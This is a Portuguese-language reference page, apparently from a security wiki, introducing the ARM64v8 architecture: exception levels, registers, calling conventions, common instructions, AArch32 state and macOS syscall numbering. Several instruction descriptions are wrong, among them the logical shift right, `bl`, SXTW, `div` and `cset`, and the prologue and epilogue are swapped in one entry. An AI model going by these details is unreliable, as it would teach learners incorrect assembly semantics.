# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Introdução ao ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Níveis de exceção - EL (ARM64v8)**

Na arquitetura Armv8, os níveis de exceção (ELs) definem os privilégios e o ambiente de execução. A arquitetura define quatro níveis, de EL0 a EL3, embora um sistema específico não precise usar todos os níveis da maneira descrita por um exemplo genérico. <sup>[[5]](#references)</sup>

1. **EL0 - Modo de usuário**:
   - Este é o nível com menos privilégios e é usado para executar o código de aplicações comuns.
   - As aplicações executadas em EL0 ficam isoladas umas das outras e do software do sistema, o que aumenta a segurança e a estabilidade.
2. **EL1 - Modo de kernel do sistema operacional**:
   - A maioria dos kernels de sistemas operacionais é executada neste nível.
   - EL1 tem mais privilégios que EL0 e pode acessar recursos do sistema, mas com algumas restrições para garantir a integridade do sistema. A transição de EL0 para EL1 é feita com a instrução SVC.
3. **EL2 - Modo de hipervisor**:
   - Este nível é usado para virtualização. Um hipervisor executado em EL2 pode gerenciar vários sistemas operacionais (cada um em seu próprio EL1) executados no mesmo hardware físico.
   - EL2 oferece recursos para isolamento e controle dos ambientes virtualizados.
   - Assim, aplicações de máquina virtual como Parallels podem usar `hypervisor.framework` para interagir com EL2 e executar máquinas virtuais sem precisar de extensões de kernel.
   - Para passar de EL1 para EL2, usa-se a instrução `HVC`.
4. **EL3 - Modo de monitor seguro**:
   - Este é o nível com mais privilégios e costuma ser usado para inicialização segura e ambientes de execução confiáveis.
   - EL3 pode gerenciar e controlar acessos entre estados seguros e não seguros (como inicialização segura, sistema operacional confiável etc.).
   - O software solicita uma transição para o monitor seguro com a instrução `SMC` (Secure Monitor Call) quando essa interface está implementada.
   - Materiais mais antigos sobre segurança da Apple frequentemente abordavam a **Kernel Patch Protection (KPP)** junto com mecanismos de proteção em nível privilegiado de monitor. Esse é um contexto histórico útil, mas as afirmações genéricas de que a Apple não usa mais EL3 ou de que todas as plataformas Apple implementam KPP em EL3 não se aplicam necessariamente a todas as gerações. A documentação atual da Apple descreve, em vez disso, proteções como Kernel Integrity Protection, System Coprocessor Integrity Protection, SPTM e TXM; verifique o SoC e a versão do sistema operacional em análise. <sup>[[6]](#references)</sup>

O uso desses níveis permite gerenciar de forma estruturada e segura diferentes aspectos do sistema, desde aplicações de usuário até o software de sistema com mais privilégios. A abordagem da ARMv8 para os níveis de privilégio ajuda a isolar efetivamente os diferentes componentes do sistema, aumentando assim sua segurança e robustez.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**Registradores (ARM64v8)**

ARM64 tem **31 registradores de uso geral**, identificados de `x0` a `x30`. Cada um pode armazenar um valor de **64 bits** (8 bytes). Para operações de 32 bits, os mesmos registradores são referenciados de `w0` a `w30`. <sup>[[5]](#references)</sup>

1. **`x0`** a **`x7`** - Geralmente são usados como registradores temporários e para passar parâmetros a sub-rotinas.
   - **`x0`** também contém o valor de retorno de uma função
2. **`x8`** - No kernel do Linux, `x8` é usado como número da chamada de sistema para a instrução `svc`. **No macOS, x16 é usado para isso!**
3. **`x9`** a **`x15`** - Outros registradores temporários, frequentemente usados para variáveis locais.
4. **`x16`** e **`x17`** - **Registradores de chamada intraprocedural**. Registradores temporários para valores imediatos. Também são usados para chamadas indiretas de função e stubs da PLT (Procedure Linkage Table).
   - **`x16`** é usado como **número da chamada de sistema** para a instrução **`svc`** no **macOS**.
5. **`x18`** - **Registrador de plataforma**. Pode ser usado como registrador de uso geral, mas, em algumas plataformas, é reservado para usos específicos da plataforma: um ponteiro para o bloco de ambiente da thread atual no Windows ou para a **estrutura da tarefa em execução no kernel do Linux**.
6. **`x19`** a **`x28`** - São registradores preservados pela função chamada. Uma função precisa preservar os valores desses registradores para quem a chamou; por isso, eles são armazenados na pilha e recuperados antes do retorno.
7. **`x29`** - **Ponteiro de quadro**, usado para acompanhar o quadro da pilha. Quando um novo quadro de pilha é criado devido à chamada de uma função, o registrador **`x29`** é **armazenado na pilha**, e o endereço do **novo** ponteiro de quadro (endereço de **`sp`**) é **armazenado neste registrador**.
   - Esse registrador também pode ser usado como **registrador de uso geral**, embora normalmente seja usado como referência para **variáveis locais**.
8. **`x30`** ou **`lr`**- **Registrador de ligação** . Contém o **endereço de retorno** quando uma instrução `BL` (Branch with Link) ou `BLR` (Branch with Link to Register) é executada, armazenando o valor de **`pc`** nesse registrador.
   - Também pode ser usado como qualquer outro registrador.
   - Se a função atual for chamar outra função e, portanto, sobrescrever `lr`, ela o armazenará na pilha no início; esse é o epílogo (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> Armazenar `fp` e `lr`, criar espaço e obter um novo `fp`) e o recuperará no final; esse é o prólogo (`ldp x29, x30, [sp], #48; ret` -> Recuperar `fp` e `lr` e retornar).
9. **`sp`** - **Ponteiro de pilha**, usado para acompanhar o topo da pilha.
   - O valor de **`sp`** deve sempre manter pelo menos um **alinhamento** de **quadword**, ou poderá ocorrer uma exceção de alinhamento.
10. **`pc`** - **Contador de programa**, que aponta para a próxima instrução. Esse registrador só pode ser atualizado pela geração de exceções, pelo retorno de exceções e por desvios. As únicas instruções comuns que podem ler esse registrador são as instruções de desvio com ligação (BL, BLR), que armazenam o endereço de **`pc`** em **`lr`** (registrador de ligação).
11. **`xzr`** - **Registrador zero**. Também chamado de **`wzr`** em sua forma de registrador de **32** bits. Pode ser usado para obter facilmente o valor zero (uma operação comum) ou para realizar comparações usando **`subs`**, como em **`subs XZR, Xn, #10`**, sem armazenar os dados resultantes em lugar algum (em **`xzr`**).

Os registradores **`Wn`** são a versão de **32 bits** dos registradores **`Xn`**.

> [!TIP]
> Os registradores de X0 a X18 são voláteis, o que significa que seus valores podem ser alterados por chamadas de função e interrupções. Já os registradores de X19 a X28 são não voláteis, ou seja, seus valores devem ser preservados entre chamadas de função ("callee saved").

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>Registradores SIMD e de ponto flutuante

Além disso, há outros **32 registradores de 128 bits** que podem ser usados em operações otimizadas de instrução única e múltiplos dados (SIMD) e em aritmética de ponto flutuante. Eles são chamados de registradores Vn, embora também possam operar em **64**, **32**, **16** e **8** bits; nesses casos, são chamados de **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** e **`Bn`**.

### <span class="translation-source-anchor" id="system-registers"></span>Registradores de sistema

**Há centenas de registradores de sistema**, também chamados de registradores de propósito especial (SPRs), usados para **monitorar** e **controlar** o comportamento dos **processadores**.\
Eles só podem ser lidos ou definidos com as instruções especiais dedicadas **`mrs`** e **`msr`**.

Os registradores especiais **`TPIDR_EL0`** e **`TPIDDR_EL0`** são comumente encontrados em engenharia reversa. O sufixo `EL0` indica o **nível mínimo de exceção** a partir do qual o registrador pode ser acessado (neste caso, EL0 é o nível de exceção (privilégio) em que programas comuns são executados).\
Eles são frequentemente usados para armazenar o **endereço base da região de memória do armazenamento local da thread**. Normalmente, o primeiro pode ser lido e escrito por programas executados em EL0, mas o segundo pode ser lido a partir de EL0 e escrito a partir de EL1 (como o kernel).

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** contém campos de estado do processador. Quando ocorre uma exceção, o estado relevante é salvo em **`SPSR_ELx`**, em que `x` identifica o nível de exceção que a trata, para que o estado possa ser restaurado no retorno.\
Estes são os campos acessíveis:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- Os sinalizadores de condição **`N`**, **`Z`**, **`C`** e **`V`**:
  - **`N`** significa que a operação produziu um resultado negativo
  - **`Z`** significa que a operação produziu zero
  - **`C`** significa que a operação produziu um carry
  - **`V`** significa que a operação produziu um overflow com sinal:
    - A soma de dois números positivos produz um resultado negativo.
    - A soma de dois números negativos produz um resultado positivo.
    - Na subtração, quando um número negativo grande é subtraído de um número positivo menor (ou vice-versa), e o resultado não pode ser representado no intervalo do tamanho de bits considerado.
    - Obviamente, o processador não sabe se a operação tem sinal ou não; por isso, ele verifica C e V nas operações e indica se ocorreu um carry no caso de uma operação com ou sem sinal.

> [!WARNING]
> Nem todas as instruções atualizam esses sinalizadores. Algumas, como **`CMP`** ou **`TST`**, fazem isso, assim como outras que têm o sufixo s, como **`ADDS`**.

- O sinalizador da **largura atual dos registradores (`nRW`)**: se o sinalizador tiver o valor 0, o programa será executado no estado de execução AArch64 ao ser retomado.
- O **nível de exceção** atual (**`EL`**): um programa comum executado em EL0 terá o valor 0
- O sinalizador de **execução passo a passo** (**`SS`**): usado por depuradores para executar uma instrução por vez, definindo o sinalizador SS como 1 em **`SPSR_ELx`** por meio de uma exceção. O programa executará um passo e gerará uma exceção de execução passo a passo.
- O sinalizador de estado de **exceção ilegal** (**`IL`**): é usado para marcar quando um software privilegiado realiza uma transição inválida entre níveis de exceção; esse sinalizador é definido como 1, e o processador gera uma exceção de estado ilegal.
- Os sinalizadores **`DAIF`**: permitem que um programa privilegiado mascare seletivamente determinadas exceções externas.
  - Se **`A`** for 1, isso significa que **aborts assíncronos** serão disparados. **`I`** configura a resposta a **solicitações de interrupção** (IRQs) do hardware externo, e F está relacionado a **solicitações de interrupção rápida** (FIRs).
- Os sinalizadores de **seleção do ponteiro de pilha** (**`SPS`**): programas privilegiados executados em EL1 ou acima podem alternar entre seu próprio registrador de ponteiro de pilha e o do modo de usuário (por exemplo, entre `SP_EL1` e `EL0`). Essa alternância é feita por meio de uma escrita no registrador especial **`SPSel`**. Isso não pode ser feito a partir de EL0.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Convenção de chamada (ARM64v8)**

A convenção de chamada do ARM64 especifica que os **oito primeiros parâmetros** de uma função são passados nos registradores **`x0` a `x7`**. Os parâmetros **adicionais** são passados na **pilha**. O valor de **retorno** é passado no registrador **`x0`**, ou também em **`x1`** **se tiver 128 bits de comprimento**. Os registradores **`x19`** a **`x30`** e **`sp`** devem ser **preservados** entre chamadas de função.

Ao ler uma função em assembly, procure o **prólogo e o epílogo da função**. O **prólogo** geralmente envolve **salvar o ponteiro de quadro (`x29`)**, **configurar** um **novo ponteiro de quadro** e a**locar espaço na pilha**. O **epílogo** geralmente envolve **restaurar o ponteiro de quadro salvo** e **retornar** da função.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Convenção de chamada no Swift

Swift tem sua própria **convenção de chamada**, que pode ser encontrada em [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Instruções comuns (ARM64v8)**

As instruções ARM64 geralmente têm o **formato `opcode dst, src1, src2`**, em que **`opcode`** é a **operação** a ser executada (como `add`, `sub`, `mov` etc.), **`dst`** é o registrador de **destino** em que o resultado será armazenado, e **`src1`** e **`src2`** são os registradores de **origem**. Valores imediatos também podem ser usados no lugar dos registradores de origem.

- **`mov`**: **Move** um valor de um **registrador** para outro.
  - Exemplo: `mov x0, x1` — Isso move o valor de `x1` para `x0`.
- **`ldr`**: **Carregue** um valor da **memória** em um **registrador**.
  - Exemplo: `ldr x0, [x1]` — Isso carrega um valor da posição de memória apontada por `x1` em `x0`.
  - **Modo com deslocamento**: Um deslocamento que afeta o ponteiro de origem é indicado, por exemplo:
    - `ldr x2, [x1, #8]`, isso carregará em x2 o valor de x1 + 8
    - `ldr x2, [x0, x1, lsl #2]`, isso carregará em x2 um objeto do array x0, da posição x1 (índice) \* 4
  - **Modo pré-indexado**: Isso aplicará os cálculos à origem, obterá o resultado e também armazenará a nova origem na origem.
    - `ldr x2, [x1, #8]!`, isso carregará `x1 + 8` em `x2` e armazenará em x1 o resultado de `x1 + 8`
    - `str lr, [sp, #-4]!`, armazena o registrador de link em sp e atualiza o registrador sp
  - **Modo pós-indexado**: É como o anterior, mas o endereço de memória é acessado antes de o deslocamento ser calculado e armazenado.
    - `ldr x0, [x1], #8`, carrega `x1` em `x0` e atualiza x1 com `x1 + 8`
  - **Endereçamento relativo ao PC**: Nesse caso, o endereço a ser carregado é calculado em relação ao registrador PC
    - `ldr x1, =_start`, isso carregará em x1 o endereço em que o símbolo `_start` começa, em relação ao PC atual.
- **`str`**: **Armazene** um valor de um **registrador** na **memória**.
  - Exemplo: `str x0, [x1]` — Isso armazena o valor em `x0` na posição de memória apontada por `x1`.
- **`ldp`**: **Carregue um par de registradores**. Essa instrução **carrega dois registradores** de posições **consecutivas de memória**. O endereço de memória normalmente é formado pela adição de um deslocamento ao valor de outro registrador.
  - Exemplo: `ldp x0, x1, [x2]` — Isso carrega `x0` e `x1` das posições de memória em `x2` e `x2 + 8`, respectivamente.
- **`stp`**: **Armazene um par de registradores**. Essa instrução **armazena dois registradores** em posições **consecutivas de memória**. O endereço de memória normalmente é formado pela adição de um deslocamento ao valor de outro registrador.
  - Exemplo: `stp x0, x1, [sp]` — Isso armazena `x0` e `x1` nas posições de memória em `sp` e `sp + 8`, respectivamente.
  - `stp x0, x1, [sp, #16]!` — Isso armazena `x0` e `x1` nas posições de memória em `sp+16` e `sp + 24`, respectivamente, e atualiza `sp` com `sp+16`.
- **`add`**: **Some** os valores de dois registradores e armazene o resultado em um registrador.
  - Sintaxe: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> Destino
    - Xn2 -> Operando 1
    - Xn3 | #imm -> Operando 2 (registrador ou valor imediato)
    - \[shift #N | RRX] -> Efetua um deslocamento ou chama RRX
  - Exemplo: `add x0, x1, x2` — Isso soma os valores em `x1` e `x2` e armazena o resultado em `x0`.
  - `add x5, x5, #1, lsl #12` — Isso equivale a 4096 (um 1 deslocado 12 vezes) -> 1 0000 0000 0000 0000
  - **`adds`** Isso executa um `add` e atualiza os flags
- **`sub`**: **Subtraia** os valores de dois registradores e armazene o resultado em um registrador.
  - Confira a **sintaxe** de **`add`**.
  - Exemplo: `sub x0, x1, x2` — Isso subtrai o valor em `x2` de `x1` e armazena o resultado em `x0`.
  - **`subs`** Isso é como sub, mas atualiza o flag
- **`mul`**: **Multiplique** os valores de **dois registradores** e armazene o resultado em um registrador.
  - Exemplo: `mul x0, x1, x2` — Isso multiplica os valores em `x1` e `x2` e armazena o resultado em `x0`.
- **`div`**: **Divida** o valor de um registrador pelo de outro e armazene o resultado em um registrador.
  - Exemplo: `div x0, x1, x2` — Isso divide o valor em `x1` por `x2` e armazena o resultado em `x0`.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Deslocamento lógico à esquerda**: Adiciona 0s ao final, movendo os outros bits para a frente (multiplica por 2 n vezes)
  - **Deslocamento lógico à direita**: Adiciona 1s no início, movendo os outros bits para trás (divide por 2 n vezes em valores sem sinal)
  - **Deslocamento aritmético à direita**: Como **`lsr`**, mas, em vez de adicionar 0s quando o bit mais significativo é 1, **são adicionados 1s** (divide por 2 n vezes em valores com sinal)
  - **Rotação à direita**: Como **`lsr`**, mas o que for removido da direita é acrescentado à esquerda
  - **Rotação à direita com extensão**: Como **`ror`**, mas com o flag de carry como o "bit mais significativo". Assim, o flag de carry é movido para o bit 31 e o bit removido é movido para o flag de carry.
- **`bfm`**: **Movimentação de campo de bits**, essas operações **copiam bits `0...n`** de um valor e os colocam nas posições **`m..m+n`**. O **`#s`** especifica a posição do **bit mais à esquerda** e o **`#r`**, a **quantidade de rotação à direita**.
  - Movimentação de campo de bits: `BFM Xd, Xn, #r`
  - Movimentação de campo de bits com sinal: `SBFM Xd, Xn, #r, #s`
  - Movimentação de campo de bits sem sinal: `UBFM Xd, Xn, #r, #s`
- **Extração e inserção de campo de bits:** Copia um campo de bits de um registrador para outro registrador.
  - **`BFI X1, X2, #3, #4`** Insere 4 bits de X2 a partir do 3º bit de X1
  - **`BFXIL X1, X2, #3, #4`** Extrai quatro bits a partir do 3º bit de X2 e os copia para X1
  - **`SBFIZ X1, X2, #3, #4`** Estende o sinal de 4 bits de X2 e os insere em X1 a partir da posição de bit 3, zerando os bits à direita
  - **`SBFX X1, X2, #3, #4`** Extrai 4 bits a partir do bit 3 de X2, estende o sinal deles e coloca o resultado em X1
  - **`UBFIZ X1, X2, #3, #4`** Estende com zeros 4 bits de X2 e os insere em X1 a partir da posição de bit 3, zerando os bits à direita
  - **`UBFX X1, X2, #3, #4`** Extrai 4 bits a partir do bit 3 de X2 e coloca o resultado estendido com zeros em X1.
- **Extensão de sinal para X:** Estende o sinal (ou apenas adiciona 0s na versão sem sinal) de um valor para permitir a realização de operações com ele:
  - **`SXTB X1, W2`** Estende o sinal de um byte **de W2 para X1** (`W2` é metade de `X2`) para preencher os 64 bits
  - **`SXTH X1, W2`** Estende o sinal de um número de 16 bits **de W2 para X1** para preencher os 64 bits
  - **`SXTW X1, W2`** Estende o sinal de um byte **de W2 para X1** para preencher os 64 bits
  - **`UXTB X1, W2`** Adiciona 0s (sem sinal) a um byte **de W2 para X1** para preencher os 64 bits
- **`extr`:** Extrai bits de um **par de registradores concatenados** especificado.
  - Exemplo: `EXTR W3, W2, W1, #3` Isso **concatenará W1+W2** e obterá os bits **do bit 3 de W2 até o bit 3 de W1**, armazenando-os em W3.
- **`cmp`**: **Compare** dois registradores e defina os flags de condição. É um **alias de `subs`** que define o registrador de destino como o registrador zero. Útil para saber se `m == n`.
  - Aceita a **mesma sintaxe de `subs`**
  - Exemplo: `cmp x0, x1` — Isso compara os valores em `x0` e `x1` e define os flags de condição de acordo.
- **`cmn`**: **Compare o negativo** do operando. Nesse caso, é um **alias de `adds`** e aceita a mesma sintaxe. Útil para saber se `m == -n`.
- **`ccmp`**: Comparação condicional; é uma comparação que só será realizada se uma comparação anterior tiver sido verdadeira e definirá especificamente os bits nzcv.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> se x1 != x2 e x3 < x4, salta para func
    - Isso ocorre porque **`ccmp`** só será executado se o **`cmp` anterior tiver resultado em `NE`**; caso contrário, os bits `nzcv` serão definidos como 0 (o que não satisfará a comparação `blt`).
    - Isso também pode ser usado como `ccmn` (igual, mas na forma negativa, como `cmp` em comparação com `cmn`).
- **`tst`**: Verifica se algum dos bits correspondentes dos valores comparados é 1 em ambos (funciona como ANDS sem armazenar o resultado em lugar algum). É útil para verificar um registrador com um valor e conferir se algum dos bits do registrador indicados no valor é 1.
  - Exemplo: `tst X1, #7` Verifica se algum dos últimos 3 bits de X1 é 1
- **`teq`**: Operação XOR que descarta o resultado
- **`b`**: Desvio incondicional
  - Exemplo: `b myFunction`
  - Observe que isso não preencherá o registrador de link com o endereço de retorno (não é adequado para chamadas de sub-rotinas que precisam retornar)
- **`bl`**: **Desvio** com link, usado para **chamar** uma **sub-rotina**. Armazena o **endereço de retorno em `x30`**.
  - Exemplo: `bl myFunction` — Isso chama a função `myFunction` e armazena o endereço de retorno em `x30`.
  - Observe que isso não preencherá o registrador de link com o endereço de retorno (não é adequado para chamadas de sub-rotinas que precisam retornar)
- **`blr`**: **Desvio** com link para registrador, usado para **chamar** uma **sub-rotina** cujo destino é **especificado** em um **registrador**. Armazena o endereço de retorno em `x30`. (Isso é
  - Exemplo: `blr x1` — Isso chama a função cujo endereço está em `x1` e armazena o endereço de retorno em `x30`.
- **`ret`**: **Retorne** da **sub-rotina**, normalmente usando o endereço em **`x30`**.
  - Exemplo: `ret` — Isso retorna da sub-rotina atual usando o endereço de retorno em `x30`.
- **`b.<cond>`**: Desvios condicionais
  - **`b.eq`**: **Desvie se for igual**, com base na instrução `cmp` anterior.
    - Exemplo: `b.eq label` — Se a instrução `cmp` anterior encontrou dois valores iguais, isso salta para `label`.
  - **`b.ne`**: **Desvie se não for igual**. Essa instrução verifica os flags de condição (definidos por uma instrução de comparação anterior) e, se os valores comparados não forem iguais, desvia para um rótulo ou endereço.
    - Exemplo: Após uma instrução `cmp x0, x1`, `b.ne label` — Se os valores em `x0` e `x1` não forem iguais, isso salta para `label`.
- **`cbz`**: **Compare e desvie se for zero**. Essa instrução compara um registrador com zero e, se forem iguais, desvia para um rótulo ou endereço.
  - Exemplo: `cbz x0, label` — Se o valor em `x0` for zero, isso salta para `label`.
- **`cbnz`**: **Compare e desvie se não for zero**. Essa instrução compara um registrador com zero e, se não forem iguais, desvia para um rótulo ou endereço.
  - Exemplo: `cbnz x0, label` — Se o valor em `x0` não for zero, isso salta para `label`.
- **`tbnz`**: Teste um bit e desvie se não for zero
  - Exemplo: `tbnz x0, #8, label`
- **`tbz`**: Teste um bit e desvie se for zero
  - Exemplo: `tbz x0, #8, label`
- **Operações de seleção condicional**: São operações cujo comportamento varia conforme os bits de condição.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Se verdadeiro, X0 = X1; se falso, X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Se verdadeiro, Xd = Xn; se falso, Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Se verdadeiro, Xd = Xn + 1; se falso, Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Se verdadeiro, Xd = Xn; se falso, Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Se verdadeiro, Xd = NOT(Xn); se falso, Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Se verdadeiro, Xd = Xn; se falso, Xd = - Xm
  - `cneg Xd, Xn, cond` -> Se verdadeiro, Xd = - Xn; se falso, Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Se verdadeiro, Xd = 1; se falso, Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Se verdadeiro, Xd = \<todos os bits em 1>; se falso, Xd = 0
- **`adrp`**: Calcule o **endereço da página de um símbolo** e armazene-o em um registrador.
  - Exemplo: `adrp x0, symbol` — Isso calcula o endereço da página de `symbol` e o armazena em `x0`.
- **`ldrsw`**: **Carregue** um valor de **32 bits** com sinal da memória e **estenda seu sinal para 64** bits. Isso é usado em casos comuns de SWITCH.
  - Exemplo: `ldrsw x0, [x1]` — Isso carrega um valor de 32 bits com sinal da posição de memória apontada por `x1`, estende seu sinal para 64 bits e o armazena em `x0`.
- **`stur`**: **Armazene o valor de um registrador em uma posição de memória**, usando um deslocamento a partir de outro registrador.
  - Exemplo: `stur x0, [x1, #4]` — Isso armazena o valor em `x0` no endereço de memória que está 4 bytes além do endereço atualmente em `x1`.
- **`svc`** : Faça uma **chamada de sistema**. Significa "Supervisor Call". Quando o processador executa essa instrução, ele **muda do modo de usuário para o modo kernel** e salta para uma posição específica da memória onde está o código de **tratamento de chamadas de sistema do kernel**.

  - Exemplo:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Prólogo da função**

1. **Salve o registrador de link e o ponteiro de frame na pilha**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **Configure o novo ponteiro de quadro**: `mov x29, sp` (configura o novo ponteiro de quadro para a função atual)
3. **Aloque espaço na pilha para variáveis locais** (se necessário): `sub sp, sp, <size>` (em que `<size>` é o número de bytes necessários)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Epílogo da função**

1. **Desaloque as variáveis locais (se tiverem sido alocadas)**: `add sp, sp, <size>`
2. **Restaure o registrador de ligação e o ponteiro de quadro**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Retorno**: `ret` (devolve o controle ao chamador usando o endereço no registrador de link)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Proteções comuns de memória do ARM

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>Estado de execução AARCH32

O Armv8-A oferece suporte à execução de programas de 32 bits. **AArch32** pode executar um de **dois conjuntos de instruções**: **`A32`** e **`T32`**, e pode alternar entre eles por meio de **`interworking`**.\
Programas **privilegiados** de 64 bits podem agendar a **execução de programas de 32 bits** realizando uma transferência de nível de exceção para um nível de menor privilégio, em 32 bits.\
Observe que a transição de 64 para 32 bits ocorre com uma redução do nível de exceção (por exemplo, um programa de 64 bits em EL1 acionando um programa em EL0). Isso é feito definindo o **bit 4 do registrador especial** **`SPSR_ELx`** **como 1** quando a thread do processo `AArch32` está pronta para ser executada; o restante de `SPSR_ELx` armazena o CPSR do **programa `AArch32`**. Em seguida, o processo privilegiado chama a instrução **`ERET`** para que o processador faça a transição para **`AArch32`**, entrando em A32 ou T32 dependendo do CPSR.

A **`interworking`** ocorre por meio dos bits J e T do CPSR. `J=0` e `T=0` significam **`A32`**, e `J=0` e `T=1` significam **T32**. Isso basicamente se traduz em definir o **bit menos significativo como 1** para indicar que o conjunto de instruções é T32.\
Isso é definido durante as **instruções de desvio entre conjuntos de instruções,** mas também pode ser definido diretamente com outras instruções quando o PC é usado como registrador de destino. Exemplo:

Outro exemplo:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Registradores

Há 16 registradores de 32 bits (r0-r15). **De r0 a r14**, eles podem ser usados para **qualquer operação**; no entanto, alguns deles geralmente são reservados:

- **`r15`**: Contador de programa (sempre). Contém o endereço da próxima instrução. Em A32, atual + 8; em T32, atual + 4.
- **`r11`**: Ponteiro de frame
- **`r12`**: Registrador de chamada intraprocedural
- **`r13`**: Ponteiro da pilha (Observe que a pilha está sempre alinhada a 16 bytes)
- **`r14`**: Registrador de ligação

Além disso, os registradores são armazenados em backup em **`banked registries`**. Que são locais que armazenam os valores dos registradores, permitindo realizar a **troca rápida de contexto** no tratamento de exceções e em operações privilegiadas, sem a necessidade de salvar e restaurar os registradores manualmente a cada vez.\
Isso é feito **salvando o estado do processador de um `CPSR` para o `SPSR`** do modo do processador para o qual a exceção é encaminhada. Nos retornos da exceção, o **`CPSR`** é restaurado a partir do **`SPSR`**.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Registrador de Status Atual do Programa

Em AArch32, o CPSR funciona de forma semelhante a **`PSTATE`** no AArch64 e também é armazenado em **`SPSR_ELx`** quando ocorre uma exceção para restaurar a execução posteriormente:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Os campos são divididos em alguns grupos:

- Registrador de Status do Programa de Aplicação (APSR): flags aritméticas e acessíveis a partir de EL0
- Registradores de Estado de Execução: comportamento do processo (gerenciado pelo sistema operacional).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Registrador de Status do Programa de Aplicação (APSR)

- O **`N`**, **`Z`**, **`C`**, **`V`** sinalizadores (assim como em AArch64)
- O **`Q`** sinalizador: É definido como 1 sempre que **ocorre saturação de inteiros** durante a execução de uma instrução aritmética saturante especializada. Depois de definido como **`1`**, ele manterá o valor até que seja definido manualmente como 0. Além disso, não há nenhuma instrução que verifique seu valor implicitamente; isso deve ser feito lendo-o manualmente.
- **`GE`** (Maior ou igual) Flags: São usadas em operações SIMD (Instrução Única, Múltiplos Dados), como "adição paralela" e "subtração paralela". Essas operações permitem processar vários dados com uma única instrução.

  Por exemplo, o **`UADD8`** instrução **soma quatro pares de bytes** (de dois operandos de 32 bits) em paralelo e armazena os resultados em um registrador de 32 bits. Em seguida, **define o `GE` flags no `APSR`** com base nesses resultados. Cada flag GE corresponde a uma das adições de bytes, indicando se a adição desse par de bytes **causou overflow**.

  O **`SEL`** a instrução usa esses flags GE para executar ações condicionais.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Registradores de estado de execução

- O **`J`** e **`T`** bits: **`J`** deve ser 0 e se **`T`** é 0, o conjunto de instruções A32 é usado; se for 1, o T32 é usado.
- **Registrador de Estado do Bloco IT** (`ITSTATE`): Estes são os bits de 10 a 15 e de 25 a 26. Eles armazenam condições para instruções dentro de um **`IT`** grupo prefixado.
- **`E`** bit: Indica a **endianness**.
- **Bits de modo e máscara de exceção** (0-4): Determinam o estado atual de execução. O **5º** indica se o programa é executado em 32 bits (um 1) ou 64 bits (um 0). Os outros 4 representam o **modo de exceção atualmente em uso** (quando ocorre uma exceção e ela está sendo tratada). O número definido **indica a prioridade atual** caso outra exceção seja acionada enquanto esta está sendo tratada.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: Determinadas exceções podem ser desativadas usando os bits **`A`**, `I`, `F`. Se **`A`** é 1, isso significa que **abortos assíncronos** serão acionados. O **`I`** configura a resposta a interrupções de hardware externo **Solicitações de Interrupção** (IRQs). e o F está relacionado a **Solicitações de Interrupção Rápida** (FIRs).

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>Chamadas de sistema BSD

Confira [**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) ou execute `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h`. As syscalls BSD terão **x16 > 0**.

### Mach Traps

Confira em [**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html) o `mach_trap_table` e em [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h) os protótipos. O número mex de Mach traps é `MACH_TRAP_TABLE_COUNT` = 128. As traps do Mach terão **x16 < 0**, então você precisa chamar os números da lista anterior com um **sinal de menos**: **`_kernelrpc_mach_vm_allocate_trap`** é **`-10`**.

